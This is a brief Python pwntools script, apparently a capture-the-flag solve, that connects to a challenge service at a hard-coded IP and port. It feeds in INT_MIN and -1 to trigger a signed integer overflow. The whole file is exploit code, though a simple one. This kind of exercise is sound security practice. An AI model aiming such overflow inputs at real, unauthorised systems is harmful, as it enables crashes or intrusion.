#!/usr/bin/env python3
from pwn import *

exe = "./main"

# Local:
io = process(exe)

# Remote:
io = remote("136.115.87.65", 31777)

io.sendlineafter(b"a = ", b"-2147483648")
io.sendlineafter(b"b = ", b"-1")

print(io.recvall().decode(errors="ignore"))